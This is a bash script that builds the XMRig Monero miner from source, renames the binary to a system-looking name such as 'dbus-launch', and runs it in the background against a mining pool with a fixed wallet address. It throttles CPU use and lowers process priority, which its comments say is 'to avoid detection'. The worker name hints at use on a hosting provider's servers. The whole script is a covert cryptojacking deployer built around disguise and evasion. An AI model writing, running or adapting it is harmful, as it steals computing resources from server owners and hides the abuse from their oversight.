#!/bin/bash
WALLET="47HxtCmFXxqVzQSGjQgBnDC1LRTrokf3aMFocbWQRxYzjhjxkfLGjzwE3PJhrCtdQkXPunr8cZZBAiEmY5W46V1UV8mFMZh"
POOL="gulf.moneroocean.stream:10128"
WORKER="cloudways"
BIN_NAME="dbus-launch"      # replace with generic name, e.g. syslogd

echo "[+] Starting setup..."

install_dependencies() {
    sudo apt update -y && sudo apt install -y git build-essential cmake libuv1-dev libssl-dev libhwloc-dev
}

build_xmrig() {
    git clone https://github.com/xmrig/xmrig.git
    cd xmrig
    mkdir build && cd build
    cmake .. -DWITH_HWLOC=ON
    make -j$(nproc)
    cd ../..
    mv xmrig/build/xmrig ./$BIN_NAME
    rm -rf xmrig
}

start_mining() {
    chmod +x ./$BIN_NAME
    # Set to 60% threads, priority 3 to avoid detection, and run in background
    core_count=$(nproc)
    threads=$((core_count*60/100))
    taskset -c 0,$((threads-1)) ./$BIN_NAME -o $POOL -u $WALLET -p $WORKER --coin monero --cpu-max-threads-hint=$threads --cpu-priority=3 --tls=false --donate-level=1 &
}

if [ ! -f "./$BIN_NAME" ]; then
    install_dependencies
    build_xmrig
fi

start_mining
